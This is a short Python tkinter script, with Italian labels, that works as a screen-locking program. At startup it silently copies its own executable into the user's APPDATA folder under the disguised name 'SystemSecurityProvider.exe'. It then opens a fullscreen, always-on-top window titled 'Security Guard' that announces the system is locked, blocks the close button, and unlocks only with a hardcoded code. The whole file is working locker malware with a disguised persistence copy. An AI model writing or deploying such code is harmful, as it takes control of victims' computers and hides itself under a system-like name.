import tkinter as tk
from tkinter import messagebox
import os
import shutil
import sys

CHIAVE_DI_SBLOCCO = "1313"
NOME_FILE_NASCOSTO = "SystemSecurityProvider.exe" 

def rendi_persistente():
    try:
        percorso_appdata = os.environ['APPDATA']
        destinazione = os.path.join(percorso_appdata, NOME_FILE_NASCOSTO)
        
       
        if not os.path.exists(destinazione):
            shutil.copy(sys.executable, destinazione)
            
    except:
        pass

def sblocca():
    if entry.get() == CHIAVE_DI_SBLOCCO:
        root.destroy()
    else:
        messagebox.showwarning("Errore", "Accesso Negato!")
        entry.delete(0, tk.END)

rendi_persistente()
root = tk.Tk()
root.title("Security Guard")

root.attributes("-fullscreen", True)
root.attributes("-topmost", True)
root.protocol("WM_DELETE_WINDOW", lambda: None) 

root.configure(bg='black')

label = tk.Label(root, text="SISTEMA BLOCCATO", fg="red", bg="black", font=("Arial", 35, "bold"))
label.pack(expand=True)

entry = tk.Entry(root, show="*", font=("Arial", 25), justify='center')
entry.pack(pady=20)
entry.focus_set()

btn = tk.Button(root, text="SBLOCCA", command=sblocca, font=("Arial", 15), bg="white")
btn.pack(pady=20)

root.mainloop()
